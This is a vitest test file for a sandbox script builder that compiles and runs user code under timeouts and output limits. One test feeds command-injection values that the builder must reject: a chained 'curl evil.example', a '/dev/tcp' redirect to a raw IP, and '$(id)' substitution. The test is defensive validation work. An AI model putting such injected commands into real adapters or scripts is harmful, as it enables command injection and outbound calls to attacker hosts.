import { javaAdapter, pythonAdapter } from '@nexora/runtime-contracts';
import { describe, expect, it } from 'vitest';
import { SUPERVISOR_GRACE_MS, prepareJob } from '../src/sandbox/prepare';
import { buildSandboxScript } from '../src/sandbox/script';
import { fixtureAdapter, makeJob } from './helpers/fixtures';

const javaScript = (files = ['Main.java']) =>
  buildSandboxScript({
    adapter: javaAdapter,
    entry: files[0] ?? 'Main.java',
    files,
    source: { kind: 'stdin' },
    encoding: 'raw',
  });

describe('buildSandboxScript', () => {
  it('works in the workspace and silences its own stderr before anything else', () => {
    const lines = javaScript().split('\n');
    expect(lines.slice(0, 4)).toEqual([
      'set -u',
      "cd '/workspace' || exit 70",
      'mkdir -p .nx || exit 70',
      'exec 2>.nx/script.err',
    ]);
  });

  it('reads the archive from stdin for Docker and from a quoted file path for Kubernetes', () => {
    expect(javaScript()).toContain('\ntar -xf - || nx_unpack=$?\n');
    const k8s = buildSandboxScript({
      adapter: pythonAdapter,
      entry: 'main.py',
      files: ['main.py'],
      source: { kind: 'file', path: '/nx/input/workspace.tar' },
      encoding: 'base64',
    });
    expect(k8s).toContain("\ntar -xf '/nx/input/workspace.tar' || nx_unpack=$?\n");
  });

  it('wraps compile and run in `timeout -s KILL` with file redirections', () => {
    const script = javaScript(['Main.java', 'util/Text.java']);
    expect(script).toContain(
      "  timeout -s KILL 30 javac -encoding UTF-8 -d .nx/classes -sourcepath . 'Main.java' </dev/null >.nx/compile.out 2>.nx/compile.err\n",
    );
    expect(script).toContain(
      "  timeout -s KILL 10 java -XX:+UseSerialGC -Xmx256m -Xss512k -XX:TieredStopAtLevel=1 -cp .nx/classes 'Main' <.nx/stdin >.nx/run.out 2>.nx/run.err\n",
    );
  });

  it('only runs the program when unpacking and compiling succeeded', () => {
    expect(javaScript()).toContain(
      'if [ "$nx_unpack" -eq 0 ] && { [ "$nx_cc" = skip ] || [ "$nx_cc" = 0 ]; }; then',
    );
  });

  it('has no compile step for interpreted languages', () => {
    const script = buildSandboxScript({
      adapter: pythonAdapter,
      entry: 'main.py',
      files: ['main.py'],
      source: { kind: 'stdin' },
      encoding: 'raw',
    });
    expect(script).not.toContain('>.nx/compile.out');
    expect(script).toContain("timeout -s KILL 10 python3 -E -s -B 'main.py' <.nx/stdin");
  });

  it('rounds time limits up to whole seconds (busybox timeout)', () => {
    const script = buildSandboxScript({
      adapter: fixtureAdapter({ compile: 'true', limits: { compileTimeoutMs: 1, runTimeoutMs: 2_500 } }),
      entry: 'prog.sh',
      files: ['prog.sh'],
      source: { kind: 'stdin' },
      encoding: 'raw',
    });
    expect(script).toContain('timeout -s KILL 1 true ');
    expect(script).toContain('timeout -s KILL 3 sh prog.sh ');
  });

  it('never sends program output to the real stdout: every capture goes through nx_file with the limit', () => {
    const script = javaScript();
    const limit = javaAdapter.limits.outputBytes;
    for (const stream of ['compile.out', 'compile.err', 'run.out', 'run.err']) {
      expect(script).toContain(`nx_file ${stream} .nx/${stream} ${limit}\n`);
    }
    // The only commands writing to stdout are printf (headers/values) and the size-bounded head.
    expect(script).toContain('if [ "$nx_n" -gt 0 ]; then head -c "$nx_n" "$2"; fi');
    expect(script).not.toMatch(/\bcat\b/);
  });

  it('kills leftover processes only when it is PID 1', () => {
    expect(javaScript()).toContain('if [ "$$" -eq 1 ]; then kill -9 -1 2>/dev/null; fi');
  });

  it('declares its encoding and ends with the end marker', () => {
    expect(javaScript()).toContain('\nnx_val format raw\n');
    expect(javaScript().trimEnd().endsWith("printf '@@NX end 0\\n\\n'\nexit 0")).toBe(true);
  });

  it('refuses adapter commands that are not simple commands', () => {
    const build = (overrides: Parameters<typeof fixtureAdapter>[0]) =>
      buildSandboxScript({
        adapter: fixtureAdapter(overrides),
        entry: 'prog.sh',
        files: ['prog.sh'],
        source: { kind: 'stdin' },
        encoding: 'raw',
      });
    expect(() => build({ run: 'sh prog.sh; curl evil.example' })).toThrow(/not a simple shell command/);
    expect(() => build({ run: 'sh prog.sh > /dev/tcp/1.2.3.4/80' })).toThrow(/not a simple shell command/);
    expect(() => build({ compile: 'make && make install' })).toThrow(/not a simple shell command/);
    expect(() => build({ run: 'sh $(id)' })).toThrow(/not a simple shell command/);
  });

  it('quotes a workspace path containing spaces or quotes', () => {
    const script = buildSandboxScript({
      adapter: fixtureAdapter(),
      entry: 'prog.sh',
      files: ['prog.sh'],
      source: { kind: 'stdin' },
      encoding: 'raw',
      workspaceDir: "/tmp/it's here",
    });
    expect(script).toContain("cd '/tmp/it'\\''s here' || exit 70");
  });
});

describe('prepareJob', () => {
  it('adds the stdin file to the archive and budgets compile + run + grace', () => {
    const job = makeJob({
      adapter: javaAdapter,
      files: [{ path: 'Main.java', content: 'class Main {}' }],
      entry: 'Main.java',
      stdin: 'forty-two',
    });
    const prepared = prepareJob(job, { source: { kind: 'stdin' }, encoding: 'raw' });
    expect(prepared.deadlineMs).toBe(
      javaAdapter.limits.compileTimeoutMs + javaAdapter.limits.runTimeoutMs + SUPERVISOR_GRACE_MS,
    );
    const archive = prepared.archive.toString('latin1');
    expect(archive).toContain('.nx/stdin');
    expect(archive).toContain('forty-two');
    expect(archive).toContain('class Main {}');
    expect(prepared.maxReportBytes).toBeGreaterThan(4 * javaAdapter.limits.outputBytes);
  });

  it('does not budget compile time for interpreted languages and allows for base64 growth', () => {
    const raw = prepareJob(makeJob(), { source: { kind: 'stdin' }, encoding: 'raw' });
    const b64 = prepareJob(makeJob(), { source: { kind: 'file', path: '/nx/input/workspace.tar' }, encoding: 'base64' });
    expect(raw.deadlineMs).toBe(pythonAdapter.limits.runTimeoutMs + SUPERVISOR_GRACE_MS);
    expect(b64.maxReportBytes).toBeGreaterThan(raw.maxReportBytes * 1.3);
  });
});
